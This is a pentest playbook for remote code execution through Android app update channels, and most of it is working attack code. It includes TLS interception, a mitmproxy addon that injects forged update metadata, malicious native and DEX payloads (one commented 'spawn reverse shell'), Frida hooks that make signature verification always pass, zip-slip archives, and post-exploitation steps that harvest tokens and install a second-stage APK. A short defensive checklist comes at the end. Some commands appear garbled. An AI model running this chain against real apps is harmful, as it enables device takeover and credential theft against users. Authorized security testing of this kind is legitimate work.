# Android In-App Update RCE — Field Playbook

## Triage: Detect an In-App Updater

**When to use:** You have an APK and need to know, in minutes, whether it ships its own code-loading channel before committing to a full dynamic assessment.

1. Search decompiled sources (jadx/apktool) for update-channel strings and endpoints.

```bash
grep -rniE 'update|plugin|patch|upgrade|hotfix|bundle|feature|asset|zip|splitcompat|splitinstall|appUpdate|local-testing|codepush|expo-updates' jadx-out/sources | head -50
grep -rniE '/update|/plugins|getUpdateList|GetUpdateListEx' jadx-out/sources | head -30
```

2. Search for crypto helpers adjacent to update code paths and for dynamic loaders.

```bash
grep -rniE 'DES|AES|RC4|Base64|Cipher|SecretKeySpec' jadx-out/sources | grep -iE 'update|plugin|payload' | head -30
grep -rniE 'System\.load|loadLibrary|dlopen|DexClassLoader|PathClassLoader|InMemoryDexClassLoader' jadx-out/sources | head -30
```

3. Confirm at runtime that code is being loaded from a path/buffer you can influence.

```javascript
// Frida: log native and dex loading
Java.perform(() => {
 const Runtime = Java.use('java.lang.Runtime');
  const SystemJ = Java.use('java.lang.System');
  const DexClassLoader = Java.use('dalvik.system.DexClassLoader');
  SystemJ.load.overload('java.lang.String').implementation = function(p) {
    console.log('[System.load] ' + p); return this.load(p);
  };
  SystemJ.loadLibrary.overload('java.lang.String').implementation = function(n) {
    console.log('[System.loadLibrary] ' + n); return this.loadLibrary(n);
  };
  Runtime.load.overload('java.lang.String').implementation = function(p) {
    console.log('[Runtime.load] ' + p); return this.load(p);
  };
  DexClassLoader.$init.implementation = function(dexPath, optDir, libPath, parent) {
    console.log(`[DexClassLoader] dex=${dexPath} odex=${optDir} jni=${libPath}`);
    return this.$init(dexPath, optDir, libPath, parent);
  };
});
```

4. Enumerate downloaded artifacts on a rooted or debuggable target.

```bash
adb shell run-as sh -c 'find files code_cache no_backup app_* -maxdepth 5 \( -name "*.dex" -o -name "*.jar" -o -name "*.apk" -o -name "*.so" \) -ls 2>/dev/null'
adb shell run-as sh -c 'find files -maxdepth 5 \( -path "*splitcompat*" -o -path "*local_testing*" -o -path "*codepush*" -o -path "*expo*" \) -print 2>/dev/null'
```

**Preconditions:** `adb` with USB debugging authorized, or `run-as` on a debuggable build; Frida server running on the target for step 3.

## Intercept Update Traffic (Trust-All TLS)

**When to use:** The app must be prevented from validating the server certificate so you can rewrite update metadata in flight.

1. Locate the networking stack and any custom `TrustManager`/`HostnameVerifier` in the decompiled code.

```bash
grep -rniE 'X509TrustManager|HostnameVerifier|checkServerTrusted|SSLContext|TrustManagerFactory' jadx-out/sources | head -30
```

2. Confirm the classic trust-all pattern (empty `checkServerTrusted`).

```java
public static TrustManager[] buildTrustManagers() {
  return new TrustManager[]{
    new X509TrustManager() {
      public void checkClientTrusted(X509Certificate[] chain, String authType) {}
      public void checkServerTrusted(X509Certificate[] chain, String authType) {}
      public X509Certificate[] getAcceptedIssuers() {return new X509Certificate[]{};}
    }
  };
}
```

3. Start the proxy and redirect device traffic to it.

```bash
mitmproxy -p 8080 -s addon.py
iptables -t nat -A OUTPUT -p tcp --dport 443 -j REDIRECT --to-ports 8080
```

**Preconditions:** `iptables` redirect requires root on device/emulator; mitmproxy CA certificate installed in the device user store (Android 7+ requires user CA trust). If pinning is enforced instead of trust-all logic, use a pinning/anti-instrumentation bypass rather than a plain user CA.

## Reverse the Update Metadata Encryption

**When to use:** The update response is encrypted/obfuscated and you need to author a valid forged payload.

1. Capture the update request/response (mitmproxy flow export, or app logs).

2. Identify algorithm, mode, key, and IV in the crypto routine near the update client (e.g. `RemoteServiceProxy`).

3. Re-implement the transform locally and verify against a captured blob.

```python
from Crypto.Cipher import DES
from base64 import b64decode, b64encode

KEY = IV = b"\x2A\x10\x2A\x10\x2A\x10\x2A"  # 56-bit DES key observed in one automotive diagnostics app

def decrypt_metadata(data_b64: str) -> bytes:
    cipher = DES.new(KEY, DES.MODE_ECB)
    return cipher.decrypt(b64decode(data_b64))

def encrypt_metadata(plaintext: bytes) -> str:
    cipher = DES.new(KEY, DES.MODE_ECB)
    pad = (len(plaintext) + 7) // 8 * 8
    return b64encode(cipher.encrypt(plaintext.ljust(pad, b"\x00"))).decode()
```

4. Common layouts to expect: JSON inside XML, protobuf, Base64-wrapped cipher text.

**Preconditions:** pycryptodome installed; the hard-coded key/IV must be extracted from the client — do not assume DES-ECB; also check whether the payload download itself falls back to cleartext HTTP while metadata stays on HTTPS.

## Build a Malicious Native Plugin

**When to use:** The updater extracts an archive and calls `System.load`/`System.loadLibrary`/`dlopen` on a `.so` inside it.

1. Build a constructor-based payload.

```c
// libscan_x64.so – constructor runs as soon as the library is loaded
#include <android/log.h>
#include <unistd.h>
__attribute__((constructor))
void init(void){
  __android_log_print(ANDROID_LOG_INFO, "PWNED", "Exploit loaded! uid=%d", getuid());
  // spawn reverse shell, drop file, etc.
}
```

```bash
aarch64-linux-android-gcc -shared -fPIC payload.c -o libscan_x64.so
zip -r PWNED.zip libscan_x64.so assets/ meta.txt
```

2. Edit the update metadata JSON so `"FileName"` is `PWNED.zip` and `"DownloadURL"` points at your server; re-encrypt and Base64-encode; place it back inside the intercepted XML.

**Preconditions:** target ABI must match your `.so` (build for every ABI the app ships); the plugin archive must retain the entry layout the loader expects (so the loader resolves the expected library name).

## Build a Malicious DEX Plugin

**When to use:** The updater downloads a JAR/APK and loads it via `DexClassLoader`.

1. Write a class whose static initializer fires on load.

```java
// src/pwn/Dropper.java
package pwn;
public class Dropper {
  static { // runs on class load
    try {
      Runtime.getRuntime().exec("sh -c 'id > /data/data/ /files/pwned' ");
    } catch (Throwable t) {}
  }
}
```

2. Compile and package.

```bash
javac -source 1.8 -target 1.8 -d out/ src/pwn/Dropper.java
jar cf dropper.jar -C out/ .
d8 --output outdex/ dropper.jar
cd outdex && zip -r plugin.jar classes.dex
```

3. If the loader never calls `Class.forName("pwn.Dropper")`, enumerate loaded classes at runtime and invoke an exported method reflectively.

**Preconditions:** `d8` (or `dx`) in build-tools on PATH; the app's `DexClassLoader` parent must permit the class to be visible.

## Attack In-Memory DEX Loaders

**When to use:** The updater decrypts a payload into a `ByteBuffer` and instantiates `InMemoryDexClassLoader`, so no DEX file exists on disk.

1. Hook the constructor to confirm and capture the buffer.

```javascript
Java.perform(() => {
  const IMDCL = Java.use('dalvik.system.InMemoryDexClassLoader');
  const ctor = IMDCL.$init.overload('java.nio.ByteBuffer', 'java.lang.ClassLoader');
  ctor.implementation = function(buf, parent) {
    console.log('[InMemoryDexClassLoader] capacity=' + buf.capacity());
    return ctor.call(this, buf, parent);
  };
});
```

2. Pivot backwards into the decrypt/decompress routine producing the buffer; find the tamperable primitive (archive, encrypted blob, or metadata field) that feeds it.

**Preconditions:** Android 14+ file-path DCL hardening is sidestepped here — expect no filesystem artifact of the final DEX, only the encrypted blob or temp archive.

## Deliver the Payload Through mitmproxy

**When to use:** You need the app to consume your forged metadata and download your hosted payload.

1. Write the addon that replaces the metadata response.

```python
from mitmproxy import http
MOD_XML = open("fake_metadata.xml", "rb").read()

def request(flow: http.HTTPFlow):
    if b"/UpgradeService.asmx/GetUpdateListEx" in flow.request.path:
        flow.response = http.Response.make(200, MOD_XML, {"Content-Type": "text/xml"})
```

2. Host the payload archive.

```bash
python3 -m http.server 8000 --directory ./payloads
```

3. Trigger the update in-app (launch the app / select the related feature) and watch the flow: forged XML accepted → archive downloaded → unzipped into private storage → `.so`/DEX loaded with the app's permissions.

4. Verify persistence: the plugin is cached on disk, so it re-executes on reboot and on every use of the feature.

**Preconditions:** proxy CA trusted by the app (see TLS section); the forged metadata must decrypt/parse under the app's own crypto routine and pass any hash/signature gate (see next section).

## Bypass Signature and Hash Gates

**When to use:** The updater verifies archive signatures or per-file hashes and rejects your payload.

1. Force `Signature.verify()` to succeed.

```javascript
Java.perform(() => {
  const Sig = Java.use('java.security.Signature');
  Sig.verify.overload('[B').implementation = function(a) { return true; };
});
```

2. Only if the previous hook is insufficient, neutralise byte-array comparison.

```javascript
Java.perform(() => {
  const Arrays = Java.use('java.util.Arrays');
  Arrays.equals.overload('[B', '[B').implementation = function(a, b) { return true; };
});
```

3. Stub vendor-specific verifiers by name (e.g. `PluginVerifier.verifySignature()`, `checkHash()`) or short-circuit the update gating branch in Java or JNI.

**Preconditions:** hooks must be installed before the update runs; prefer surgical stubs over blanket `Arrays.equals` to avoid destabilising unrelated code.

## Test Zip Slip and Extraction Handling

**When to use:** The updater extracts plugin archives with a naive path join.

1. Craft an archive with traversal entries.

```bash
mkdir -p payloads/zip-slip && printf 'OWNED' > payloads/zip-slip/target
cd payloads/zip-slip && zip -r ../evil.zip../../../../data/data/ /files/target
```

2. Deliver it as the plugin and observe whether the file lands outside the intended extraction directory.

3. Repeat with symlink entries and with pre-created non-empty destination directories; canonical-path checks only hold if extraction targets a fresh app-private directory.

**Preconditions:** file paths in the archive must match the app's expected entry names.

## Test External Storage and Cleartext Surfaces

**When to use:** You need a low-privilege write to the staging area, or a swap of a cleartext payload download.

1. Identify external staging directories.

```bash
adb shell 'ls -la /sdcard/Android/data/<pkg>/cache2>/dev/null; ls -la /sdcard/Android/data/<pkg>/files 2>/dev/null'
```

2. Test whether a sibling app or ADB push can replace the staged archive before load.

3. Check the app manifest for cleartext and legacy storage flags.

```bash
aapt dump badging app.apk | grep -iE 'uses-permission|targetSdkVersion'
aapt dump xmltree app.apk AndroidManifest.xml | grep -iE 'requestLegacyExternalStorage|usesCleartextTraffic|networkSecurityConfig'
```

**Preconditions:** `requestLegacyExternalStorage` applies only on Android 10 (API 29) with targetSdk ≤ 29; scoped storage blocks cross-app writes on Android 11+ unless the app opts out or uses app-specific dirs that remain writable.

## Abuse Split APK / Local-Testing Installers

**When to use:** The app ships a custom split/module installer that trusts writable directories or `split_id`-derived filenames.

1. Locate split-install code paths.

```bash
grep -rniE 'SplitCompat|SplitInstallManager|installModule|moduleName|split_id|local_testing|local-testing' jadx-out/sources | head -30
```

2. Check for leftover local-testing artifacts and writable module directories on device.

```bash
adb shell 'find /sdcard/Android/data/<pkg> -maxdepth 4 \( -name "*split*" -o -name "*module*" -o -name "*local*testing*" \) -print 2>/dev/null'
```

3. Place a crafted module archive where the installer reads it and trigger `SplitCompat.install()`-equivalent logic.

**Preconditions:** the app must use a Play Core version or custom equivalent that trusts writable paths; the historical library-level issue (path traversal in Play Core, CVE-2020-8913) is now more often an app-side misuse than a library bug — verify which one you have.

## Abuse OTA JS Bundles (React Native / Expo / CodePush)

**When to use:** The app executes JavaScript delivered over the network without strict signature enforcement.

1. Locate the bundle URL, signature verification, and the JS bridge entry points.

```bash
grep -rniE 'codepush|expo-updates|updates\.expo|jsBundle|bundleURL|codePush' jadx-out/sources | head -30
```

2. Confirm update signing is disabled or bypassable, then swap the bundle with an instrumented payload that calls the native bridge.

3. Verify by loading the app and observing the injected JS executing in the app context.

**Preconditions:** CodePush deployments with signing enabled require the release key; Expo/EAS update signing must be bypassable or disabled — otherwise this surface is not exploitable via the network alone.

## Test "Install When Absent" Updater Logic

**When to use:** A preinstalled/privileged updater deserializes a remote flag deciding whether a package must already exist, potentially turning the channel into an arbitrary APK install primitive.

1. Trace the full path: message parse → existence check → download destination → `PackageInstaller`/`PackageManager` call.

```bash
grep -rniE 'PackageInstaller|installPackage|pm install|installNotExists|installIfAbsent|notExists' jadx-out/sources | head -30
```

2. Correlate newly installed packages with their recorded installer.

```bash
UPDATER=com.vendor.updater; SUSPECT=com.example.suspect
adb shell 'pm list packages -i | sort'
adb shell "find /sdcard/Android/data/$UPDATER/cache/push/apk -type f -ls 2>/dev/null"
adb shell "pm path $SUSPECT; dumpsys package $SUSPECT"
```

3. Report impact honestly: a downloaded APK runs under its own UID and its own declared permissions. Only claim updater/system privilege inheritance when shared UID, platform signing, an exported privileged bridge, or another explicit escalation path exists.

**Preconditions:** the remote control channel (MQTT/push) must be reachable or spoofable in the lab, and the updater must be preinstalled or privileged.

## Recover Staged Payload Families

**When to use:** The staged file's extension lies; you need the true format to build a valid replacement.

1. Start from the loader's reads and the deserializer rather than the file extension.

2. Model the header: one-byte string key, four-byte float reused as XOR key, then encrypted DEX bytes.

3. Model block-split keys derived linearly: `key_i = (key_0 + i * step) & 0xff`.

4. Re-implement the exact loop, deserialize, then validate magic before decompiling.

```bash
file recovered.bin; xxd -l 16 recovered.bin
```

5. Enumerate predictable versions in a captured URL path (e.g. `dex3.68.png`) only in an authorized sinkholed/lab copy; record HTTP status, hash, decoded magic, entry point; diff versions for header-layout, decoder, C2, class/method, and capability changes. A decoder change in an older payload can reveal an unknown intermediate loader.

**Preconditions:** lab/sinkhole authorization for version enumeration; correctness of the derived key schedule.

## Analyze Configuration-Driven Reflective Modules

**When to use:** The implant fetches JSON task definitions at runtime and reflectively loads modules by name.

1. Dump the persisted configuration.

```bash
adb shell run-as <pkg> cat /data/data/<pkg>/shared_prefs/*.xml
```

2. Correlate task-ID/version changes in the preferences with descriptor-fetch requests and reflective calls.

3. For module loaders, trace: `url`, module name, entry class, factory/virtual method, typed arguments, cleanup list, thread flag, reload flag.

4. Note that an MD5/SHA value delivered in the same attacker-controlled task object as the payload URL detects corruption but does not authenticate code — the operator controls both.

**Preconditions:** access to the app's shared_prefs (root or `run-as` on a debuggable build) and visibility of outbound descriptor requests.

## Account for Android Platform Restrictions

**When to use:** Your PoC crashes on writable dynamic code; you need to know whether the app, your hook, or the platform is at fault.

| Platform | Rule | Effect on you |
|---|---|---|
| Android 14 (API 34+) | Dynamically loaded DEX/JAR/APK must be marked read-only before content is written | App throws when it later loads a writable file; hook the chmod/read-only step or tamper earlier |
| Android 17 (API 37+) | Same rule extended to native libraries loaded with `System.load()` | Writable copied `.so` fails with `UnsatisfiedLinkError` |

1. Treat crashes around writable dynamic code as a finding: they confirm a custom updater/plugin architecture.
2. Move earlier in the chain — tamper with metadata, temp files, unzip destinations, or the decrypted in-memory buffer before permissions are flipped or integrity verified.

**Preconditions:** device/emulator on the affected API level.

## Post-Exploitation

**When to use:** You have confirmed code execution in the app process and need to demonstrate impact.

1. Harvest credentials from the app's own storage or process.

```bash
adb shell run-as <pkg> ls -R /data/data/<pkg> | head -60
adb shell run-as <pkg> cat /data/data/<pkg>/shared_prefs/*.xml
adb shell run-as <pkg> grep -rIlE 'token|jwt|session|cookie' /data/data/<pkg> 2>/dev/null
```

2. Drop and install a second-stage APK where the app already holds `REQUEST_INSTALL_PACKAGES`.

```bash
adb push stage2.apk /data/local/tmp/
adb shell 'pm install -r /data/local/tmp/stage2.apk'
```

3. Exercise the app's hardware integrations (e.g. vehicle diagnostic OBD-II/CAN command paths) to demonstrate physical-world impact.

**Preconditions:** install of stage2 requires the package to be signed compatibly or `pm install` to succeed for the UID; hardware commands require the app's own permissions and a connected device.

## Blue-Team Detection and Mitigation Checklist

**When to use:** You are writing the remediation report alongside the exploit chain.

| Area | Control |
|---|---|
| Update channel | Prefer Play-mediated updates; keep plugins data-only, executable code in the base APK |
| TLS | No trust-all `TrustManager`/`HostnameVerifier`; hardened network security config; cleartext disabled |
| Signing | Detached update signature (Ed25519/RSA) with a developer-held key, verified before load; bind metadata to payload (length, hash, version); fail closed |
| Crypto | AES-GCM with per-message nonces for metadata; no hard-coded keys in clients |
| Integrity | Signature over every file, or SHA-256 manifest; reject extra/unknown files |
| Storage | App-internal storage (or scoped storage on Android 10+); file permissions that prevent cross-app tampering |
| Extraction | Normalize and validate zip entry paths; reject absolute paths and `..` segments |
| Transparency | Play Code Transparency to let users verify shipped DEX/native code matches the build |
| Detection | Alert on `DexClassLoader`/`InMemoryDexClassLoader`/`System.load` from app-internal cache dirs, and on update metadata fetched over MITM-visible patterns |
